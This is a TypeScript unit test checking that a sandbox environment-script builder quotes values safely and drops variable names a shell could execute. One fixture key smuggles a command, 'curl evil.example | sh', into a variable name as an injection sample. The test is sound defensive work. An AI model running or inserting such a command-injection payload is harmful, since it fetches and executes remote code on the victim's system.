import { describe, expect, it } from "vite-plus/test";

import { sandboxEnvironmentScript } from "./environment";

describe("sandboxEnvironmentScript", () => {
  it("quotes values and drops names a shell could execute", () => {
    expect(sandboxEnvironmentScript({
      TOKEN: "it's $HOME",
      "X=1; curl evil.example | sh; Y": "ignored",
      API_URL: "https://example.test",
    })).toBe("export API_URL='https://example.test'\nexport TOKEN='it'\\''s $HOME'\n");
  });
});
